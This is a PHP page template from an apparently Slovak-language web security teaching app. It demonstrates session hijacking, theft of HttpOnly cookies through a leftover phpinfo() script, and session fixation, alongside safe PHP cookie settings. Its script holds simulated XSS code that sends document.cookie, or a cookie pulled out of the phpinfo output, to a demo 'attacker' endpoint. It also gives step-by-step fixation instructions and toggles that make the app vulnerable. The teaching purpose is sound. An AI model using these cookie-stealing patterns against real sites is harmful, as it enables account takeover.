<?php
/** @var \Framework\Support\LinkGenerator $link */
/** @var \Framework\Auth\AppUser $user */
/** @var string $sessionName */
/** @var string $sessionId */
/** @var bool $secureFlags */
/** @var bool $regenerate */
/** @var bool $phpinfoEnabled */
/** @var string|null $idBeforeLogin */

$title = 'Session hijacking a bezpečné cookies';
$slide = '19–20';
$modes = [];
require __DIR__ . '/../_Partials/header.php';

$onOff = fn(bool $on, string $good, string $bad) => $on
    ? '<span class="badge text-bg-success">' . e($good) . '</span>'
    : '<span class="badge text-bg-danger">' . e($bad) . '</span>';
?>
<p>
    „Krádež“ cookie so session ID – útočník sa ňou prihlási pod účtom obete bez znalosti hesla. Session ID
    sa dá získať cez XSS, odchytávanie paketov (bez HTTPS), malvér, alebo ho útočník obeti podstrčí
    (session fixation). Ukážka mení skutočnú session cookie tejto aplikácie.
</p>

<div class="row g-4">
    <div class="col-lg-6">
        <div class="card mb-3">
            <div class="card-header">1. Vaša session</div>
            <div class="card-body">
                <div>Prihlásený: <strong><?= $user->isLoggedIn() ? e($user->getName()) : '— nie —' ?></strong>
                    <?php if (!$user->isLoggedIn()) { ?>
                        (<a href="<?= e(App\Configuration::LOGIN_URL) ?>">prihlásiť</a>)
                    <?php } ?>
                </div>
                <div>Session ID (server): <code><?= e($sessionName) ?>=<?= e($sessionId) ?></code></div>
                <div class="mt-2">Čo vidí JavaScript (<code>document.cookie</code>):</div>
                <pre class="output small mb-2" id="js-cookie"></pre>
                <div id="js-cookie-verdict" class="mb-2"></div>
                <button class="btn btn-sm btn-danger" id="steal-btn">Simulovať XSS: poslať document.cookie útočníkovi</button>
                <a class="btn btn-sm btn-outline-dark" href="<?= $link->url('attacker.index') ?>">Server útočníka</a>
                <div id="steal-result" class="small mt-2"></div>
            </div>
        </div>

        <div class="card mb-3">
            <div class="card-header">2. Príznaky session cookie (slajd 20)</div>
            <div class="card-body">
                <div class="mb-2">HttpOnly + SameSite=Lax: <?= $onOff($secureFlags, 'zapnuté', 'vypnuté') ?></div>
                <form method="post" action="<?= $link->url('session.flags') ?>" class="mb-2">
                    <input type="hidden" name="on" value="<?= $secureFlags ? '0' : '1' ?>">
                    <button class="btn btn-sm <?= $secureFlags ? 'btn-outline-danger' : 'btn-success' ?>">
                        <?= $secureFlags ? 'Vypnúť príznaky (zraniteľné)' : 'Zapnúť HttpOnly a SameSite=Lax' ?>
                    </button>
                </form>
                <div class="small text-body-secondary">
                    Skontrolujte v nástrojoch vývojára: F12 → Application/Úložisko → Cookies → stĺpce
                    HttpOnly a SameSite. Príznak <code>Secure</code> tu chýba, lebo aplikácia beží cez HTTP.
                </div>
            </div>
        </div>

        <div class="card mb-3">
            <div class="card-header">3. Zabudnutý skript s <code>phpinfo()</code></div>
            <div class="card-body">
                <div class="mb-2">Skript phpinfo: <?= $onOff(!$phpinfoEnabled, 'odstránený', 'dostupný') ?>
                    <?php if ($phpinfoEnabled) { ?>
                        – <a href="<?= $link->url('session.phpinfo') ?>" target="_blank">otvoriť</a>
                    <?php } ?>
                </div>
                <form method="post" action="<?= $link->url('session.phpinfoToggle') ?>" class="mb-2">
                    <input type="hidden" name="on" value="<?= $phpinfoEnabled ? '0' : '1' ?>">
                    <button class="btn btn-sm <?= $phpinfoEnabled ? 'btn-success' : 'btn-outline-danger' ?>">
                        <?= $phpinfoEnabled ? 'Odstrániť phpinfo zo servera' : 'Vrátiť phpinfo na server' ?>
                    </button>
                </form>
                <p class="small mb-2">
                    Prečo nie? <code>phpinfo()</code> vypíše hlavičku <code>Cookie</code> z požiadavky – teda aj session
                    cookie s príznakom HttpOnly. XSS skript si stránku stiahne cez <code>fetch()</code> a cookie z nej
                    vytiahne. (Navyše prezradí verzie SW, cesty a konfiguráciu servera.)
                </p>
                <button class="btn btn-sm btn-danger" id="phpinfo-btn">Simulovať XSS: prečítať cookie cez phpinfo</button>
                <div id="phpinfo-result" class="small mt-2 font-monospace text-break"></div>
            </div>
        </div>

        <div class="card mb-3">
            <div class="card-header">4. Session fixation</div>
            <div class="card-body">
                <div class="mb-2"><code>session_regenerate_id(true)</code> po prihlásení:
                    <?= $onOff($regenerate, 'zapnuté', 'vypnuté') ?></div>
                <form method="post" action="<?= $link->url('session.regenerate') ?>" class="d-inline">
                    <input type="hidden" name="on" value="<?= $regenerate ? '0' : '1' ?>">
                    <button class="btn btn-sm <?= $regenerate ? 'btn-outline-danger' : 'btn-success' ?>">
                        <?= $regenerate ? 'Vypnúť (zraniteľné)' : 'Zapnúť' ?>
                    </button>
                </form>
                <form method="post" action="<?= $link->url('session.fixate') ?>" class="d-inline">
                    <button class="btn btn-sm btn-danger">Podstrčiť session ID „<?= e(App\Controllers\SessionController::FIXED_SESSION_ID) ?>“</button>
                </form>
                <?php if ($idBeforeLogin !== null) { ?>
                    <div class="mt-2 small">
                        Session ID pred prihlásením: <code><?= e($idBeforeLogin) ?></code><br>
                        Session ID po prihlásení: <code><?= e($sessionId) ?></code>
                        <?= $idBeforeLogin === $sessionId
                            ? '<span class="badge text-bg-danger">rovnaké – útočník ho pozná!</span>'
                            : '<span class="badge text-bg-success">zmenené</span>' ?>
                    </div>
                <?php } ?>
                <ol class="small mt-2 mb-0">
                    <li>Vypnite regeneráciu, odhláste sa a kliknite na „Podstrčiť session ID“ (simuluje útočníka,
                        ktorý obeti nastavil cookie).</li>
                    <li>Prihláste sa (obeť). Session ID zostane <code><?= e(App\Controllers\SessionController::FIXED_SESSION_ID) ?></code>.</li>
                    <li>V inom prehliadači nastavte cookie <code>PHPSESSID=<?= e(App\Controllers\SessionController::FIXED_SESSION_ID) ?></code>
                        – útočník je prihlásený ako obeť.</li>
                    <li>So zapnutou regeneráciou dostane obeť po prihlásení nové ID a útok zlyhá.</li>
                </ol>
            </div>
        </div>
    </div>
    <div class="col-lg-6">
        <?php
        $codeKind = 'safe';
        $codeTitle = 'Session cookie v PHP (pred session_start() alebo v php.ini)';
        $code = <<<'PHP'
session_set_cookie_params([
    'httponly' => true,   // JavaScript cookie neprečíta (document.cookie)
    'secure'   => true,   // posiela sa len cez HTTPS
    'samesite' => 'Lax',  // neposiela sa pri požiadavkách z cudzích stránok (CSRF)
]);
session_start();
PHP;
        require __DIR__ . '/../_Partials/code.php';

        $codeTitle = 'Po úspešnom prihlásení – ochrana proti session fixation';
        $code = <<<'PHP'
if (password_verify($password, $user->getPassword())) {
    session_regenerate_id(true);  // nové ID, staré sa zneplatní
    $_SESSION['user'] = $user->getId();
}

// php.ini: session.use_strict_mode = 1  – neprijímať neznáme session ID
PHP;
        require __DIR__ . '/../_Partials/code.php';
        ?>
        <div class="alert alert-info small">
            <strong>Ochrana:</strong>
            <ul class="mb-0">
                <li>cookie s príznakmi <code>HttpOnly</code>, <code>Secure</code>, <code>SameSite</code> + komunikácia len cez HTTPS,</li>
                <li><code>session_regenerate_id(true)</code> po prihlásení,</li>
                <li>nenechávať na serveri skript s <code>phpinfo()</code>,</li>
                <li>HttpOnly nezastaví XSS – skript útočníka stále môže posielať požiadavky v mene používateľa.</li>
            </ul>
        </div>
    </div>
</div>

<script>
    const sessionName = <?= json_encode($sessionName) ?>;
    const stealUrl = <?= json_encode($link->url('attacker.steal'), JSON_HEX_TAG | JSON_HEX_AMP) ?>;
    const phpinfoUrl = <?= json_encode($link->url('session.phpinfo'), JSON_HEX_TAG | JSON_HEX_AMP) ?>;

    document.getElementById('js-cookie').textContent = document.cookie || '(prázdne)';
    const visible = document.cookie.split('; ').some(c => c.startsWith(sessionName + '='));
    document.getElementById('js-cookie-verdict').innerHTML = visible
        ? '<span class="badge text-bg-danger">Session cookie je pre JavaScript viditeľná – XSS ju ukradne</span>'
        : '<span class="badge text-bg-success">Session cookie nie je viditeľná (HttpOnly)</span>';

    document.getElementById('steal-btn').addEventListener('click', () => {
        new Image().src = stealUrl + '&data=' + encodeURIComponent(document.cookie || '(nič)');
        document.getElementById('steal-result').textContent = 'Odoslané: ' + (document.cookie || '(nič)');
    });

    document.getElementById('phpinfo-btn').addEventListener('click', async () => {
        const out = document.getElementById('phpinfo-result');
        const res = await fetch(phpinfoUrl);
        if (!res.ok) {
            out.textContent = 'phpinfo nie je dostupné (HTTP ' + res.status + ') – útok zlyhal.';
            return;
        }
        const html = await res.text();
        const m = html.match(new RegExp(sessionName + '=([A-Za-z0-9,-]+)'));
        if (m) {
            new Image().src = stealUrl + '&data=' + encodeURIComponent('cez phpinfo: ' + sessionName + '=' + m[1]);
            out.textContent = 'Nájdené v phpinfo a odoslané útočníkovi: ' + sessionName + '=' + m[1];
        } else {
            out.textContent = 'Cookie sa v phpinfo nenašla.';
        }
    });
</script>
